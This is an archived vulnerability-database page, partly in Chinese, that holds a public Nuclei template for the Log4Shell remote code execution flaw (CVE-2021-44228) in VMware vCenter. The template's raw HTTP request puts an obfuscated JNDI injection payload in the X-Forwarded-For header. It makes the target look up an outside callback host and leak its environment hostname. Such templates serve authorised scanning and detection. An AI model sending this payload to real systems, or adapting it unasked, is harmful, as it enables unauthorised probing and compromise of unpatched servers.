---
title: 'vmware-vcenter-log4j-rce: VMware VCenter - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware VCenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/pMnbw7KlqIPbVfAaUrwcfcsy8MCR9vPCUGDXZ7DVz5spCsj1G4S5eY8KID5iTOc8LGV2ky6ByWYUtRTYSUDujkBEBAvmPE5WN9waCNew1NHOpJZ0y1jdDoqArVudxLY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-log4j-rce.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/vmware-vcenter-log4j-jndi-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/vmware-vcenter-log4shell-rce
- https://www.acunetix.com/vulnerabilities/web/vmware-vcenter-log4shell-rce/
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://blogs.vmware.com/security/2021/12/investigating-cve-2021-44228-log4shell-vulnerability.html
- https://www.sprocketsecurity.com/blog/how-to-exploit-log4j-vulnerabilities-in-vmware-vcenter
- https://github.com/puzzlepeaches/Log4jCenter
- https://www.rapid7.com/db/modules/exploit/multi/http/vmware_vcenter_log4shell/
- https://nvd.nist.gov/vuln/detail/cve-2021-44228
---

# vmware-vcenter-log4j-rce: VMware VCenter - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pMnbw7KlqIPbVfAaUrwcfcsy8MCR9vPCUGDXZ7DVz5spCsj1G4S5eY8KID5iTOc8LGV2ky6ByWYUtRTYSUDujkBEBAvmPE5WN9waCNew1NHOpJZ0y1jdDoqArVudxLY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware VCenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware VCenter is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-vcenter-log4j-rce

info:
  name: VMware VCenter - Remote Code Execution (Apache Log4j)
  author: _0xf4n9x_
  severity: critical
  description: |
    VMware VCenter is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://github.com/advisories/GHSA-jfh8-c2jp-5v3q
    - https://twitter.com/tnpitsecurity/status/1469429810216771589
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-78,CWE-502
    cpe: cpe:2.3:a:vmware:vcenter_server:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"VMware VCenter"
    product: vcenter_server
    vendor: vmware
  tags: cve,cve2021,rce,jndi,log4j,vcenter,vmware,oast,kev,vuln

http:
  - raw:
      - |
        GET /websso/SAML2/SSO/vsphere.local?SAMLRequest= HTTP/1.1
        Host: {{Hostname}}
        X-Forwarded-For: ${jndi:${lower:d}n${lower:s}://${env:hostName}.{{interactsh-url}}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Match for extracted ${hostName} variable

    extractors:
      - type: regex
        group: 1
        regex:
          - '([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${hostName} in output
        part: interactsh_request
# digest: 4a0a00473045022053c027d73e42438754c6507109a39bb7a15ad47c3776fe7f2b2bac4da104bd01022100b55a0f20b8b69dcaa207320b1414f21727446658c178d71aca3c9242b804d77a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-vcenter-log4j-rce-vmware-vcenter-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_vmware-vcenter-log4j-rce-vmware-vcenter-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-log4j-rce.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/vmware-vcenter-log4j-jndi-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/vmware-vcenter-log4shell-rce
- https://www.acunetix.com/vulnerabilities/web/vmware-vcenter-log4shell-rce/
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://blogs.vmware.com/security/2021/12/investigating-cve-2021-44228-log4shell-vulnerability.html
- https://www.sprocketsecurity.com/blog/how-to-exploit-log4j-vulnerabilities-in-vmware-vcenter
- https://github.com/puzzlepeaches/Log4jCenter
- https://www.rapid7.com/db/modules/exploit/multi/http/vmware_vcenter_log4shell/
- https://nvd.nist.gov/vuln/detail/cve-2021-44228
